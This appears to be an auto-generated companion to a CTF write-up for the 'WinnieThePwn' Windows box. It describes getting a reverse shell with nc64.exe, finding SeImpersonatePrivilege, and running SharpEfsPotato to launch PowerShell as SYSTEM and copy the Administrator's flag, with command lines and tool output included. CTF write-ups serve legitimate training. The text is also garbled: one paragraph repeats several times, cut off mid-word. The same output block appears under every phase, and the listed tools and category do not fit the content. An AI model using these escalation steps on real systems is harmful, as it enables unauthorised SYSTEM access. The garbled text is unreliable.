# WinnieThePwn

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-4064C0296F9AEB81`
> Repository: ept-team/equinor-ctf-2025
> Original path: writeups/boot2root/PotatoHead (root)/WinnieThePwn/README.md
> Source: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/WinnieThePwn/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** Equinor CTF 2025
**Difficulty:** 

## Description

After getting the user flag I uploaded nc64.exe to get a reverse shell, and winpeas for mapping out potential local privilege escalation possibilities. Winpeas was immediately detected and removed by Windows Defender. I therefore did a manual enumeration instead. I checked the systeminfo to figure out the OS version and checked the account privileges of the nt service\mssqlserver account. The box was a Window Server 2022 and the user we had a shell as had the following privileges: From this i see that 'Seimpersonateprivilege' is enabled. The Seimpersonateprivilege also known as the "Impersonate a client after authentication" is a right that is enabled by default for the Device's Local Servic

## Concept

After getting the user flag I uploaded nc64.exe to get a reverse shell, and winpeas for mapping out potential local privilege escalation possibilities. Winpeas was immediately detected and removed by Windows Defender. I therefore did a manual enumeration instead. I checked the systeminfo to figure out the OS version and checked the account privileges of the nt service\mssqlserver account. The box was a Window Server 2022 and the user we had a shell as had the following privileges: From this i see that 'Seimpersonateprivilege' is enabled. The Seimpersonateprivilege also known as the "Impersonate a client after authentication" is a right that is enabled by default for the Device's Local Servic

## Objective

Reproduce the documented solution for WinnieThePwn and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Writeup
- Writeup (command 2)
- Writeup (command 3)

## Tools

strings, file

## Phases

### analysis: Writeup

After getting the user flag I uploaded nc64.exe to get a reverse shell, and winpeas for mapping out potential local privilege escalation possibilities. Winpeas was immediately detected and removed by Windows Defender. I therefore did a manual enumeration instead. I checked the systeminfo to figure out the OS version and checked the account privileges of the nt service\mssqlserver account. The box was a Window Server 2022 and the user we had a shell as had the following privileges: From this i se

Documented artifact:
whoami /priv

PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                               State   
============================= ========================================= ========
SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled
SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled 
SeManageVolumePrivilege       Perform volume maintenance tasks          Enabled 
SeImpersonatePrivilege        Impersonate a client after authentication Enabled 
SeCreateGlobalPrivilege       Create global objects                     Enabled 
SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled

C:\Windows\system32>

**Expected:** whoami /priv
...
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/03221952-0f66-4bb6-83b1-788b9678f042/\03221952-0f66-4bb6-83b1-788b9678f042\03221952-0f66-4bb6-83b1-788b9678f042
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

### analysis: Writeup (command 2)

After getting the user flag I uploaded nc64.exe to get a reverse shell, and winpeas for mapping out potential local privilege escalation possibilities. Winpeas was immediately detected and removed by Windows Defender. I therefore did a manual enumeration instead. I checked the systeminfo to figure out the OS version and checked the account privileges of the nt service\mssqlserver account. The box was a Window Server 2022 and the user we had a shell as had the following privileges: From this i se

Documented artifact:
PS C:\Users\Public> .\potato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "cat C:\Users\Administrator\flag.txt | Set-Content C:\Users\Public\root.txt"
.\potato.exe -p C:\Windows\system32\WindowsPowerShell\v1.0\powershell.exe -a "cat C:\Users\Administrator\flag.txt | Set-Content C:\Users\Public\root.txt"

**Expected:** whoami /priv
...
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/03221952-0f66-4bb6-83b1-788b9678f042/\03221952-0f66-4bb6-83b1-788b9678f042\03221952-0f66-4bb6-83b1-788b9678f042
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

### analysis: Writeup (command 3)

After getting the user flag I uploaded nc64.exe to get a reverse shell, and winpeas for mapping out potential local privilege escalation possibilities. Winpeas was immediately detected and removed by Windows Defender. I therefore did a manual enumeration instead. I checked the systeminfo to figure out the OS version and checked the account privileges of the nt service\mssqlserver account. The box was a Window Server 2022 and the user we had a shell as had the following privileges: From this i se

Documented artifact:
PS C:\Users\Public> more root.txt
more root.txt
<REDACTED_FLAG>

PS C:\Users\Public>

**Expected:** whoami /priv
...
SharpEfsPotato by @bugch3ck
  Local privilege escalation from SeImpersonatePrivilege using EfsRpc.

  Built from SweetPotato by @_EthicalChaos_ and SharpSystemTriggers/SharpEfsTrigger by @cube0x0.

[+] Triggering name pipe access on evil PIPE \\localhost/pipe/03221952-0f66-4bb6-83b1-788b9678f042/\03221952-0f66-4bb6-83b1-788b9678f042\03221952-0f66-4bb6-83b1-788b9678f042
df1941c5-fe89-4e79-bf10-463657acf44d@ncalrpc:
[x]RpcBindingSetAuthInfo failed with status 0x6d3
[+] Server connected to our evil RPC pipe
[+] Duplicated impersonation token ready for process creation
[+] Intercepted and authenticated successfully, launching program
[+] Process created, enjoy!

## Source

- Repository: `ept-team/equinor-ctf-2025`
- Path: `writeups/boot2root/PotatoHead (root)/WinnieThePwn/README.md`
- Commit: `98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d`
- URL: https://github.com/ept-team/equinor-ctf-2025/blob/98ff144e0fb6b99be4d85ddb6eaa17aa6a81568d/writeups/boot2root/PotatoHead%20(root)/WinnieThePwn/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
